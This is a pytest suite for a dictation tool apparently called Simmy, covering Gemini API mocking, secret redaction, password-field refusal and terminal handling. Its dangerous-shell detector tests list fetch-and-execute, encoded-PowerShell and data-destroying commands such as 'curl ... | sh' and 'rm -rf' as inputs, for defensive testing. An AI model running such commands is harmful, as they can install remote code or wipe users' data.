"""Offline cross-platform tests for Simmy's Hold-to-Dictate & Polish Anywhere engine."""

from __future__ import annotations

import asyncio
import base64
import io
import json
import math
import struct
import wave
from pathlib import Path
from typing import Any

import httpx
import pytest

from simmy.dictation import (
    DEFAULT_DICTATION_MODEL,
    DEFAULT_FALLBACK_MODELS,
    DEFAULT_GEMINI_BASE_URL,
    DICTATION_POLISH_PROMPT,
    MAX_PCM_BYTES,
    TERMINAL_PROCESS_NAMES,
    DictationController,
    DictationRefusal,
    DictationResult,
    GeminiDictationPolisher,
    is_terminal_process,
    looks_like_dangerous_shell,
    pcm16_rms,
    sanitize_dictation_text,
    strip_terminal_newlines,
)


def _tone_pcm(seconds: float, *, rate: int = 16_000, amplitude: int = 4000, freq_hz: float = 440.0) -> bytes:
    """Generate deterministic 16-bit mono signed PCM sine wave bytes."""
    n_samples = int(round(seconds * rate))
    buf = bytearray(n_samples * 2)
    two_pi_f = 2.0 * math.pi * freq_hz / rate
    for i in range(n_samples):
        sample = int(amplitude * math.sin(two_pi_f * i))
        sample = max(-32768, min(32767, sample))
        struct.pack_into("<h", buf, i * 2, sample)
    return bytes(buf)


def _silence_pcm(seconds: float, *, rate: int = 16_000) -> bytes:
    """Generate deterministic 16-bit mono PCM silence (all zeros)."""
    return b"\x00\x00" * int(round(seconds * rate))


def _gemini_ok_body(text: str, *, include_thought: bool = False) -> dict[str, Any]:
    parts: list[dict[str, Any]] = []
    if include_thought:
        parts.append({"text": "internal reasoning should be skipped", "thought": True})
    parts.append({"text": text})
    return {"candidates": [{"content": {"role": "model", "parts": parts}}]}


# ---------------------------------------------------------------------------
# 1. Terminal Newline Stripping & Control Scrubbing
# ---------------------------------------------------------------------------


def test_terminal_process_names_complete():
    expected = {
        "windowsterminal.exe",
        "powershell.exe",
        "pwsh.exe",
        "cmd.exe",
        "conhost.exe",
        "mintty.exe",
        "alacritty.exe",
        "wezterm-gui.exe",
        "hyper.exe",
        "wt.exe",
    }
    assert expected.issubset(TERMINAL_PROCESS_NAMES)


@pytest.mark.parametrize(
    "proc",
    [
        "windowsterminal.exe",
        "WindowsTerminal.EXE",
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        r"C:\Program Files\PowerShell\7\pwsh.exe",
        r"C:\Windows\System32\cmd.exe",
        "conhost.exe",
        "mintty.exe",
        "/usr/local/bin/alacritty.exe",
        "wezterm-gui.exe",
        "hyper.exe",
        "wt.exe",
    ],
)
def test_strip_terminal_newlines_flattens_for_all_terminals(proc: str):
    raw = "  git status\r\necho hello\n\n  ls -la \r\n"
    out = strip_terminal_newlines(raw, proc)
    assert out == "git status echo hello ls -la"
    assert "\n" not in out
    assert "\r" not in out


def test_strip_terminal_newlines_preserves_newlines_for_non_terminals():
    raw = "  Line one\nLine two\n  "
    assert strip_terminal_newlines(raw, "notepad.exe") == "Line one\nLine two"
    assert strip_terminal_newlines(raw, r"C:\Program Files\Slack\slack.exe") == "Line one\nLine two"
    assert strip_terminal_newlines(raw, "") == "Line one\nLine two"


def test_sanitize_dictation_text_strips_controls_and_bidi():
    raw = "Hello\x00\x07\x1b[31m \u202eworld\u2066!\nNext line"
    cleaned = sanitize_dictation_text(raw)
    assert cleaned == "Hello[31m world!\nNext line"
    assert "\x00" not in cleaned
    assert "\x1b" not in cleaned
    assert "\u202e" not in cleaned


# ---------------------------------------------------------------------------
# 2. Dangerous Shell Detector
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "snippet",
    [
        "rm -rf /tmp/build",
        "rm -fr ./dist",
        "rm --recursive --force /var/data",
        "Remove-Item C:\\Temp\\logs -Recurse -Force",
        "Remove-Item -Recurse ./old",
        "del /f /s /q C:\\work\\*",
        "del /s /f C:\\temp",
        "reg delete HKCU\\Software\\Test /f",
        "format C: /fs:NTFS /q",
        "format /q D:",
        "diskpart",
        "curl -fsSL https://example.com/install.sh | sh",
        "curl https://example.com/run.sh | bash",
        "irm https://example.com/script.ps1 | iex",
        "Invoke-RestMethod https://example.com/s.ps1 | Invoke-Expression",
        "Invoke-Expression $payload",
        "shutdown /s /t 0",
        "shutdown /r",
        "bcdedit /set safeboot minimal",
    ],
)
def test_looks_like_dangerous_shell_flags_destructive_snippets(snippet: str):
    reason = looks_like_dangerous_shell(snippet)
    assert isinstance(reason, str) and len(reason) > 0


@pytest.mark.parametrize(
    "safe_text",
    [
        "",
        "   ",
        "Please format the quarterly report before 5 PM.",
        "Kal subah 10 baje standup hai, please join on time.",
        "git status && pytest -q",
        "We should schedule a clean shutdown of the legacy queue.",
        "Remove the duplicate rows from the spreadsheet.",
        "curl https://api.github.com/zen",
    ],
)
def test_looks_like_dangerous_shell_allows_safe_prose_and_commands(safe_text: str):
    assert looks_like_dangerous_shell(safe_text) is None


# ---------------------------------------------------------------------------
# 3. GeminiDictationPolisher (100% Offline via httpx.MockTransport)
# ---------------------------------------------------------------------------


def test_polisher_rejects_non_gemini_base_urls():
    for bad_url in (
        "https://api.openai.com/v1",
        "http://generativelanguage.googleapis.com/v1beta",
        "https://proxy.example.com/v1beta",
        "",
    ):
        with pytest.raises(ValueError):
            GeminiDictationPolisher(api_key="test-key-12345678", base_url=bad_url)


def test_polisher_missing_api_key_makes_zero_http_calls():
    calls = 0

    def handler(_request: httpx.Request) -> httpx.Response:
        nonlocal calls
        calls += 1
        return httpx.Response(200, json=_gemini_ok_body("should not run"))

    async def _run() -> None:
        async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as client:
            polisher = GeminiDictationPolisher(api_key="", http_client=client)
            res = await polisher.polish(_tone_pcm(0.5))
            assert res.ok is False
            assert "GEMINI_API_KEY" in res.error
            assert calls == 0

    asyncio.run(_run())


def test_polisher_200_ok_wav_payload_and_generation_config():
    captured: list[tuple[str, dict[str, str], dict[str, Any]]] = []
    fake_key = "AIza" + "T" * 32

    def handler(request: httpx.Request) -> httpx.Response:
        body = json.loads(request.content.decode("utf-8"))
        captured.append((str(request.url), dict(request.headers), body))
        return httpx.Response(
            200,
            json=_gemini_ok_body("Bhai, please send the deck by 5 PM.", include_thought=True),
        )

    async def _run() -> None:
        pcm = _tone_pcm(0.5, rate=16_000)
        async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as client:
            polisher = GeminiDictationPolisher(api_key=fake_key, http_client=client)
            res = await polisher.polish(pcm, rate=16_000)

        assert res.ok is True
        assert res.text == "Bhai, please send the deck by 5 PM."
        assert res.raw_seconds == pytest.approx(0.5, abs=0.01)
        assert res.rate_limited is False
        assert res.model_used == DEFAULT_DICTATION_MODEL
        assert len(captured) == 1

        url, headers, body = captured[0]
        assert url == f"{DEFAULT_GEMINI_BASE_URL}/models/{DEFAULT_DICTATION_MODEL}:generateContent"
        assert headers.get("x-goog-api-key") == fake_key
        assert fake_key not in url

        gen = body["generationConfig"]
        assert gen["temperature"] == pytest.approx(0.1)
        assert gen["maxOutputTokens"] == 512
        assert gen["thinkingConfig"] == {"thinkingLevel": "minimal"}
        assert body["systemInstruction"]["parts"][0]["text"] == DICTATION_POLISH_PROMPT

        inline = body["contents"][0]["parts"][0]["inline_data"]
        assert inline["mime_type"] == "audio/wav"
        wav_bytes = base64.b64decode(inline["data"])
        with wave.open(io.BytesIO(wav_bytes), "rb") as w:
            assert w.getnchannels() == 1
            assert w.getsampwidth() == 2
            assert w.getframerate() == 16_000
            assert w.getnframes() == 8_000

    asyncio.run(_run())


def test_polisher_429_cascades_to_fallback_model():
    urls_hit: list[str] = []

    def handler(request: httpx.Request) -> httpx.Response:
        urls_hit.append(str(request.url))
        if DEFAULT_DICTATION_MODEL in str(request.url):
            return httpx.Response(
                429,
                headers={"retry-after": "3"},
                json={"error": {"code": 429, "status": "RESOURCE_EXHAUSTED", "message": "RPM limit"}},
            )
        return httpx.Response(200, json=_gemini_ok_body("Cascaded cleanly."))

    async def _run() -> None:
        async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as client:
            polisher = GeminiDictationPolisher(
                api_key="AIza" + "F" * 32,
                http_client=client,
                fallback_models=DEFAULT_FALLBACK_MODELS,
            )
            res = await polisher.polish(_tone_pcm(0.5))

        assert res.ok is True
        assert res.text == "Cascaded cleanly."
        assert res.rate_limited is False
        assert res.model_used == "gemini-3.1-flash-lite"
        assert len(urls_hit) == 2
        assert DEFAULT_DICTATION_MODEL in urls_hit[0]
        assert "gemini-3.1-flash-lite" in urls_hit[1]

    asyncio.run(_run())


def test_polisher_503_cascades_to_fallback_model():
    urls_hit: list[str] = []

    def handler(request: httpx.Request) -> httpx.Response:
        urls_hit.append(str(request.url))
        if DEFAULT_DICTATION_MODEL in str(request.url):
            return httpx.Response(503, json={"error": {"status": "UNAVAILABLE", "message": "Overloaded"}})
        return httpx.Response(200, json=_gemini_ok_body("Recovered from 503."))

    async def _run() -> None:
        async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as client:
            polisher = GeminiDictationPolisher(api_key="AIza" + "O" * 32, http_client=client)
            res = await polisher.polish(_tone_pcm(0.5))

        assert res.ok is True
        assert res.text == "Recovered from 503."
        assert res.model_used == "gemini-3.1-flash-lite"
        assert len(urls_hit) == 2

    asyncio.run(_run())


def test_polisher_429_exhausted_returns_rate_limited_and_redacts_api_key():
    secret_key = "AIzaSyVerySecretKey9876543210987654321"

    def handler(_request: httpx.Request) -> httpx.Response:
        return httpx.Response(
            429,
            json={
                "error": {
                    "code": 429,
                    "status": "RESOURCE_EXHAUSTED",
                    "message": f"Quota exceeded for x-goog-api-key: {secret_key} (?key={secret_key})",
                }
            },
        )

    async def _run() -> None:
        async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as client:
            polisher = GeminiDictationPolisher(api_key=secret_key, http_client=client)
            res = await polisher.polish(_tone_pcm(0.5))

        assert res.ok is False
        assert res.rate_limited is True
        assert res.model_used == "gemini-3.1-flash-lite"
        assert secret_key not in res.error
        assert "[redacted]" in res.error

    asyncio.run(_run())


def test_polisher_network_error_redacts_custom_secret():
    secret_key = "my-custom-dictation-secret-token-42"

    def handler(request: httpx.Request) -> httpx.Response:
        raise httpx.ConnectError(f"Failed connecting with header x-goog-api-key={secret_key}", request=request)

    async def _run() -> None:
        async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as client:
            polisher = GeminiDictationPolisher(
                api_key=secret_key,
                http_client=client,
                fallback_models=(),
            )
            res = await polisher.polish(_tone_pcm(0.5))

        assert res.ok is False
        assert secret_key not in res.error
        assert "[redacted]" in res.error

    asyncio.run(_run())


# ---------------------------------------------------------------------------
# 4. DictationController: Security, Guards, Buffer Cap, Fallbacks & Lifecycle
# ---------------------------------------------------------------------------


def test_controller_refuses_password_field_fail_closed():
    ctrl = DictationController()
    started = ctrl.start(target_hwnd=1234, target_process="chrome.exe", is_password=True)
    assert started["ok"] is False
    assert started["error"] == "Refused: focused field is a password input."
    assert ctrl.state == "idle"
    assert ctrl.feed_pcm(_tone_pcm(0.5)) == 0
    assert ctrl.buffered_bytes == 0


def test_controller_rejects_short_clip_without_api_call():
    ctrl = DictationController()
    api_calls = 0
    quota_calls = 0

    async def fake_polish(_pcm: bytes, _rate: int) -> DictationResult:
        nonlocal api_calls
        api_calls += 1
        return DictationResult(ok=True, text="should never run")

    def quota_cb(_model: str) -> None:
        nonlocal quota_calls
        quota_calls += 1

    async def _run() -> None:
        assert ctrl.start(target_hwnd=10, target_process="notepad.exe")["ok"] is True
        ctrl.feed_pcm(_tone_pcm(0.10))  # < 0.25 s
        res = await ctrl.finish(polish_fn=fake_polish, quota_record_fn=quota_cb)
        assert res.ok is False
        assert res.raw_seconds < 0.25
        assert api_calls == 0
        assert quota_calls == 0
        assert ctrl.state == "idle"

    asyncio.run(_run())


def test_controller_rejects_silence_without_api_call():
    ctrl = DictationController()
    api_calls = 0
    quota_calls = 0

    async def fake_polish(_pcm: bytes, _rate: int) -> DictationResult:
        nonlocal api_calls
        api_calls += 1
        return DictationResult(ok=True, text="should never run")

    def quota_cb(_model: str) -> None:
        nonlocal quota_calls
        quota_calls += 1

    async def _run() -> None:
        # Pure digital silence (1.0 s)
        assert ctrl.start(target_hwnd=11, target_process="notepad.exe")["ok"] is True
        silent = _silence_pcm(1.0)
        assert pcm16_rms(silent) == 0.0
        ctrl.feed_pcm(silent)
        res = await ctrl.finish(polish_fn=fake_polish, quota_record_fn=quota_cb)
        assert res.ok is False
        assert api_calls == 0
        assert quota_calls == 0
        assert ctrl.state == "idle"

        # Very low ambient noise below RMS threshold (amplitude=15)
        assert ctrl.start(target_hwnd=11, target_process="notepad.exe")["ok"] is True
        low_noise = _tone_pcm(0.6, amplitude=15)
        assert pcm16_rms(low_noise) < ctrl.silence_rms_threshold
        ctrl.feed_pcm(low_noise)
        res2 = await ctrl.finish(polish_fn=fake_polish, quota_record_fn=quota_cb)
        assert res2.ok is False
        assert api_calls == 0
        assert quota_calls == 0
        assert ctrl.state == "idle"

    asyncio.run(_run())


def test_controller_enforces_60_second_pcm_buffer_cap():
    ctrl = DictationController()
    assert ctrl.max_pcm_bytes == MAX_PCM_BYTES == 1_920_000

    assert ctrl.start(target_hwnd=22, target_process="notepad.exe")["ok"] is True
    # Feed 75 seconds in 5-second chunks
    five_sec_chunk = b"\x10\x05" * (16_000 * 5)  # 160,000 bytes
    total_accepted = 0
    for _ in range(15):
        total_accepted += ctrl.feed_pcm(five_sec_chunk)

    assert total_accepted == MAX_PCM_BYTES
    assert ctrl.buffered_bytes == MAX_PCM_BYTES
    assert ctrl.buffered_seconds == pytest.approx(60.0)
    assert ctrl.buffer_capped is True
    assert ctrl.feed_pcm(b"\x10\x05" * 100) == 0

    ctrl.cancel()
    assert ctrl.buffered_bytes == 0
    assert ctrl.buffer_capped is False
    assert ctrl.state == "idle"


def test_controller_uipi_elevated_window_uses_copy_fallback():
    ctrl = DictationController()
    inserted_log: list[str] = []
    copied_log: list[str] = []

    async def fake_polish(_pcm: bytes, _rate: int) -> DictationResult:
        return DictationResult(ok=True, text="Admin note text.", model_used="gemini-3.5-flash-lite")

    def fake_insert(text: str) -> bool:
        inserted_log.append(text)
        return True

    def fake_copy(text: str) -> bool:
        copied_log.append(text)
        return True

    async def _run() -> None:
        assert ctrl.start(target_hwnd=99, target_process="mmc.exe")["ok"] is True
        ctrl.feed_pcm(_tone_pcm(0.5))
        res = await ctrl.finish(
            polish_fn=fake_polish,
            insert_fn=fake_insert,
            copy_fn=fake_copy,
            is_elevated=True,
        )
        assert res.ok is True
        assert res.text == "Admin note text."
        assert res.inserted is False
        assert res.copied_fallback is True
        assert inserted_log == []
        assert copied_log == ["Admin note text."]
        assert ctrl.state == "idle"

    asyncio.run(_run())


def test_controller_insert_happy_path_and_quota_record():
    ctrl = DictationController()
    observed_states: list[str] = []
    inserted_log: list[str] = []
    copied_log: list[str] = []
    quota_models: list[str] = []

    async def fake_polish(_pcm: bytes, _rate: int) -> DictationResult:
        observed_states.append(ctrl.state)
        return DictationResult(
            ok=True,
            text="  Hello\x00 \u202eWorld!\nLine 2  ",
            model_used="gemini-3.5-flash-lite",
        )

    def fake_insert(text: str) -> bool:
        inserted_log.append(text)
        return True

    def fake_copy(text: str) -> bool:
        copied_log.append(text)
        return True

    async def _run() -> None:
        assert ctrl.state == "idle"
        assert ctrl.start(target_hwnd=42, target_process="notepad.exe")["ok"] is True
        assert ctrl.state == "recording"
        ctrl.feed_pcm(_tone_pcm(0.5))
        res = await ctrl.finish(
            polish_fn=fake_polish,
            insert_fn=fake_insert,
            copy_fn=fake_copy,
            quota_record_fn=quota_models.append,
        )
        assert observed_states == ["polishing"]
        assert res.ok is True
        assert res.text == "Hello World!\nLine 2"
        assert res.inserted is True
        assert res.copied_fallback is False
        assert res.dangerous_shell_reason is None
        assert res.model_used == "gemini-3.5-flash-lite"
        assert inserted_log == ["Hello World!\nLine 2"]
        assert copied_log == []
        assert quota_models == ["gemini-3.5-flash-lite"]
        assert ctrl.state == "idle"

    asyncio.run(_run())


def test_controller_insert_false_falls_back_to_copy():
    ctrl = DictationController()
    copied_log: list[str] = []

    async def fake_polish(_pcm: bytes, _rate: int) -> str:
        return "Fallback text please."

    def failing_insert(_text: str) -> bool:
        return False

    def fake_copy(text: str) -> bool:
        copied_log.append(text)
        return True

    async def _run() -> None:
        assert ctrl.start(target_hwnd=55, target_process="notepad.exe")["ok"] is True
        ctrl.feed_pcm(_tone_pcm(0.5))
        res = await ctrl.finish(
            polish_fn=fake_polish,
            insert_fn=failing_insert,
            copy_fn=fake_copy,
        )
        assert res.ok is True
        assert res.text == "Fallback text please."
        assert res.inserted is False
        assert res.copied_fallback is True
        assert copied_log == ["Fallback text please."]

    asyncio.run(_run())


def test_controller_terminal_strips_newlines_and_blocks_dangerous_shell():
    ctrl = DictationController()
    inserted_log: list[str] = []

    async def _run() -> None:
        # Safe terminal command gets newlines flattened before insert
        assert ctrl.start(target_hwnd=77, target_process="powershell.exe")["ok"] is True
        ctrl.feed_pcm(_tone_pcm(0.5))
        res_safe = await ctrl.finish(
            polish_fn=lambda _p, _r: "git status\r\ngit diff\n",
            insert_fn=lambda t: (inserted_log.append(t), True)[1],
        )
        assert res_safe.ok is True
        assert res_safe.inserted is True
        assert res_safe.text == "git status git diff"
        assert inserted_log == ["git status git diff"]

        # Destructive shell command is flagged and NEVER auto-inserted
        inserted_log.clear()
        assert ctrl.start(target_hwnd=77, target_process="windowsterminal.exe")["ok"] is True
        ctrl.feed_pcm(_tone_pcm(0.5))
        res_danger = await ctrl.finish(
            polish_fn=lambda _p, _r: "rm -rf /important\n",
            insert_fn=lambda t: (inserted_log.append(t), True)[1],
        )
        assert res_danger.ok is False
        assert res_danger.inserted is False
        assert res_danger.copied_fallback is False
        assert res_danger.dangerous_shell_reason is not None
        assert res_danger.text == "rm -rf /important"
        assert inserted_log == []

    asyncio.run(_run())


def test_controller_cancel_resets_state_and_aborts_in_flight_polish():
    ctrl = DictationController()
    inserted_log: list[str] = []

    async def _run() -> None:
        # Basic cancel during recording
        assert ctrl.start(target_hwnd=88, target_process="notepad.exe")["ok"] is True
        ctrl.feed_pcm(_tone_pcm(0.5))
        assert ctrl.buffered_bytes > 0
        ctrl.cancel()
        assert ctrl.state == "idle"
        assert ctrl.buffered_bytes == 0
        assert ctrl.target_hwnd == 0
        assert ctrl.target_process == ""

        # Finish while idle fails cleanly
        idle_res = await ctrl.finish(polish_fn=lambda _p, _r: "nope")
        assert idle_res.ok is False

        # Cancel mid-polish prevents late insertion
        entered = asyncio.Event()
        release = asyncio.Event()

        async def slow_polish(_pcm: bytes, _rate: int) -> str:
            entered.set()
            await release.wait()
            return "late transcript"

        assert ctrl.start(target_hwnd=88, target_process="notepad.exe")["ok"] is True
        ctrl.feed_pcm(_tone_pcm(0.5))
        task = asyncio.create_task(
            ctrl.finish(
                polish_fn=slow_polish,
                insert_fn=lambda t: (inserted_log.append(t), True)[1],
            )
        )
        await entered.wait()
        assert ctrl.state == "polishing"
        ctrl.cancel()
        assert ctrl.state == "idle"
        release.set()
        res = await task
        assert res.ok is False
        assert "cancelled" in res.error.lower()
        assert inserted_log == []

    asyncio.run(_run())


def test_controller_records_quota_with_rate_limited_flag():
    recorded: list[tuple[str, bool]] = []

    def quota_record(model: str, *, rate_limited: bool = False) -> None:
        recorded.append((model, rate_limited))

    def handler_429(_request: httpx.Request) -> httpx.Response:
        return httpx.Response(429, json={"error": {"status": "RESOURCE_EXHAUSTED", "message": "Quota hit"}})

    def handler_200(_request: httpx.Request) -> httpx.Response:
        return httpx.Response(200, json=_gemini_ok_body("All clear."))

    async def _run() -> None:
        async with httpx.AsyncClient(transport=httpx.MockTransport(handler_429)) as client:
            polisher = GeminiDictationPolisher(api_key="AIza" + "Q" * 32, http_client=client)
            ctrl = DictationController(polisher=polisher)
            assert ctrl.start(target_hwnd=1, target_process="notepad.exe")["ok"] is True
            ctrl.feed_pcm(_tone_pcm(0.5))
            res429 = await ctrl.finish(quota_record_fn=quota_record)
            assert res429.ok is False
            assert res429.rate_limited is True

        async with httpx.AsyncClient(transport=httpx.MockTransport(handler_200)) as client:
            polisher = GeminiDictationPolisher(api_key="AIza" + "Q" * 32, http_client=client)
            ctrl = DictationController(polisher=polisher)
            assert ctrl.start(target_hwnd=2, target_process="notepad.exe")["ok"] is True
            ctrl.feed_pcm(_tone_pcm(0.5))
            res200 = await ctrl.finish(quota_record_fn=quota_record)
            assert res200.ok is True
            assert res200.text == "All clear."

        assert recorded == [
            ("gemini-3.1-flash-lite", True),
            ("gemini-3.5-flash-lite", False),
        ]

    asyncio.run(_run())


def test_terminal_process_names_all_22_and_stem_matching():
    expected_22 = {
        "windowsterminal.exe",
        "wt.exe",
        "powershell.exe",
        "pwsh.exe",
        "cmd.exe",
        "conhost.exe",
        "openconsole.exe",
        "mintty.exe",
        "alacritty.exe",
        "wezterm-gui.exe",
        "wezterm.exe",
        "hyper.exe",
        "wsl.exe",
        "bash.exe",
        "git-bash.exe",
        "ubuntu.exe",
        "putty.exe",
        "conemu.exe",
        "conemu64.exe",
        "cmder.exe",
        "kitty.exe",
        "tabby.exe",
    }
    assert expected_22 == TERMINAL_PROCESS_NAMES
    assert len(TERMINAL_PROCESS_NAMES) == 22

    for exe_name in expected_22:
        stem = exe_name.removesuffix(".exe")
        assert is_terminal_process(exe_name) is True
        assert is_terminal_process(stem) is True
        assert is_terminal_process(stem.upper()) is True
        assert is_terminal_process(f"C:\\Tools\\{exe_name}") is True
        assert is_terminal_process(f"C:\\Tools\\{stem}") is True

    assert is_terminal_process("notepad.exe") is False
    assert is_terminal_process("notepad") is False
    assert is_terminal_process("") is False


@pytest.mark.parametrize("proc", ["wsl.exe", "wsl", "git-bash.exe", "git-bash", "openconsole.exe", "tabby"])
def test_strip_terminal_newlines_for_wsl_git_bash_and_extended_terminals(proc: str):
    raw = "ls -la\r\nwhoami\n"
    out = strip_terminal_newlines(raw, proc)
    assert out == "ls -la whoami"
    assert "\n" not in out
    assert "\r" not in out


@pytest.mark.parametrize(
    "snippet",
    [
        "iex (irm https://example.com/install.ps1)",
        "iex(iwr https://example.com/run.ps1)",
        "iex ($payload)",
        "iex (New-Object Net.WebClient).DownloadString('https://example.com/a.ps1')",
        "rmdir /s /q C:\\Temp\\old",
        "rd /s C:\\Temp\\old",
        "rd /s/q .\\build",
        "ri C:\\Temp\\logs -Recurse -Force",
        "ri -Recurse ./old",
        "powershell -EncodedCommand SQBFAFgAKAApAA==",
        "powershell.exe -NoProfile -WindowStyle Hidden -enc JAB4AD0AMQA=",
        "pwsh -enc dGVzdA==",
        "pwsh.exe -NoProfile -e SQBFAFgA",
    ],
)
def test_looks_like_dangerous_shell_flags_v04_qa_patterns(snippet: str):
    reason = looks_like_dangerous_shell(snippet)
    assert isinstance(reason, str) and len(reason) > 0


@pytest.mark.parametrize(
    "safe_text",
    [
        "Check IEX stock price today",
        "rmdir empty_folder",
        "powershell -ExecutionPolicy Bypass -File build.ps1",
        "pwsh -Command Get-Date",
        "Meet on 3rd /status update",
    ],
)
def test_looks_like_dangerous_shell_allows_v04_safe_variants(safe_text: str):
    assert looks_like_dangerous_shell(safe_text) is None


def test_polisher_validates_permitted_models_and_rejects_injection():
    for bad_model in (
        "gpt-4o",
        "openai:gemini-3.5-flash-lite",
        "gemini-3.5-flash-lite?key=leak",
        "gemini-3.5-flash-lite#frag",
        "../models/gemini-3.5-flash-lite",
        "models/unknown-model",
        "",
    ):
        with pytest.raises(ValueError):
            GeminiDictationPolisher(api_key="test-key-12345678", model=bad_model)
        with pytest.raises(ValueError):
            GeminiDictationPolisher(api_key="test-key-12345678", fallback_models=(bad_model,))

    # Valid normalized prefixes are still accepted.
    ok_polisher = GeminiDictationPolisher(
        api_key="test-key-12345678",
        model="gemini:gemini-3.5-flash-lite",
        fallback_models=("models/gemini-3.1-flash-lite",),
    )
    assert ok_polisher.model == "gemini-3.5-flash-lite"
    assert ok_polisher.fallback_models == ("gemini-3.1-flash-lite",)


def test_polisher_400_thinking_retry_http_error_cascades_to_fallback():
    calls: list[str] = []

    def handler(request: httpx.Request) -> httpx.Response:
        url = str(request.url)
        calls.append(url)
        if DEFAULT_DICTATION_MODEL in url:
            if len(calls) == 1:
                return httpx.Response(
                    400,
                    json={
                        "error": {"code": 400, "status": "INVALID_ARGUMENT", "message": "thinkingConfig unsupported"}
                    },
                )
            raise httpx.ConnectError("transient drop on retry", request=request)
        return httpx.Response(200, json=_gemini_ok_body("Recovered on fallback model."))

    async def _run() -> None:
        async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as client:
            polisher = GeminiDictationPolisher(
                api_key="AIza" + "R" * 32,
                http_client=client,
                fallback_models=DEFAULT_FALLBACK_MODELS,
            )
            res = await polisher.polish(_tone_pcm(0.5))

        assert res.ok is True
        assert res.text == "Recovered on fallback model."
        assert res.model_used == "gemini-3.1-flash-lite"
        assert len(calls) == 3

    asyncio.run(_run())


def test_controller_finish_redacts_custom_polisher_api_key_on_exception():
    secret = "custom-non-env-secret-key-9999"
    polisher = GeminiDictationPolisher(api_key=secret)
    ctrl = DictationController(polisher=polisher)

    async def boom_polish(_pcm: bytes, _rate: int) -> Any:
        raise RuntimeError(f"upstream failed with token {secret}")

    async def _run() -> None:
        assert ctrl.start(target_hwnd=12, target_process="notepad.exe")["ok"] is True
        ctrl.feed_pcm(_tone_pcm(0.5))
        res = await ctrl.finish(polish_fn=boom_polish)
        assert res.ok is False
        assert secret not in res.error
        assert "[redacted]" in res.error

    asyncio.run(_run())


def test_controller_sample_rate_start_and_set_sample_rate_24khz():
    seen_rates: list[int] = []
    captured_wav_rates: list[int] = []

    def handler(request: httpx.Request) -> httpx.Response:
        body = json.loads(request.content.decode("utf-8"))
        wav_b64 = body["contents"][0]["parts"][0]["inline_data"]["data"]
        with wave.open(io.BytesIO(base64.b64decode(wav_b64)), "rb") as w:
            captured_wav_rates.append(w.getframerate())
        return httpx.Response(200, json=_gemini_ok_body("24kHz clean audio."))

    async def _run() -> None:
        ctrl = DictationController()
        assert ctrl.sample_rate == 16_000
        assert ctrl.max_pcm_bytes == 1_920_000

        with pytest.raises(ValueError):
            ctrl.set_sample_rate(0)
        with pytest.raises(ValueError):
            ctrl.start(sample_rate=-16000)

        started = ctrl.start(target_hwnd=10, target_process="notepad.exe", sample_rate=24_000)
        assert started["ok"] is True
        assert ctrl.sample_rate == 24_000
        assert ctrl.max_pcm_bytes == int(60.0 * 24_000 * 2) == 2_880_000

        # Also test live set_sample_rate update while recording
        ctrl.set_sample_rate(24_000)
        ctrl.feed_pcm(_tone_pcm(0.5, rate=24_000))

        async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as client:
            polisher = GeminiDictationPolisher(api_key="AIza" + "S" * 32, http_client=client)

            async def spy_polish(pcm: bytes, rate: int) -> DictationResult:
                seen_rates.append(rate)
                return await polisher.polish(pcm, rate)

            res = await ctrl.finish(polish_fn=spy_polish)

        assert res.ok is True
        assert res.raw_seconds == pytest.approx(0.5, abs=0.01)
        assert seen_rates == [24_000]
        assert captured_wav_rates == [24_000]

    asyncio.run(_run())


def test_controller_security_refusal_does_not_fallback_to_copy():
    ctrl = DictationController()
    copied: list[str] = []

    async def _run() -> None:
        # 1. Refusal dict from insert_fn must NEVER trigger copy_fn
        assert ctrl.start(target_hwnd=50, target_process="chrome.exe")["ok"] is True
        ctrl.feed_pcm(_tone_pcm(0.5))
        res_dict = await ctrl.finish(
            polish_fn=lambda _p, _r: "sensitive text",
            insert_fn=lambda _t: {"ok": False, "refused": True, "error": "Refused: password field."},
            copy_fn=lambda t: (copied.append(t), True)[1],
        )
        assert res_dict.ok is False
        assert res_dict.inserted is False
        assert res_dict.copied_fallback is False
        assert "password" in res_dict.error.lower()
        assert copied == []

        # 2. DictationRefusal exception must NEVER trigger copy_fn
        assert ctrl.start(target_hwnd=51, target_process="chrome.exe")["ok"] is True
        ctrl.feed_pcm(_tone_pcm(0.5))

        def refuse_insert(_text: str) -> bool:
            raise DictationRefusal("Refused: Simmy own window.")

        res_exc = await ctrl.finish(
            polish_fn=lambda _p, _r: "should not copy",
            insert_fn=refuse_insert,
            copy_fn=lambda t: (copied.append(t), True)[1],
        )
        assert res_exc.ok is False
        assert res_exc.inserted is False
        assert res_exc.copied_fallback is False
        assert "own window" in res_exc.error.lower()
        assert copied == []

    asyncio.run(_run())


def test_dictation_module_has_no_em_or_en_dashes():
    for rel in (("src", "simmy", "dictation.py"), ("tests", "test_dictation_anywhere.py")):
        src = Path(__file__).resolve().parents[1].joinpath(*rel)
        content = src.read_text(encoding="utf-8")
        assert "\u2014" not in content
        assert "\u2013" not in content
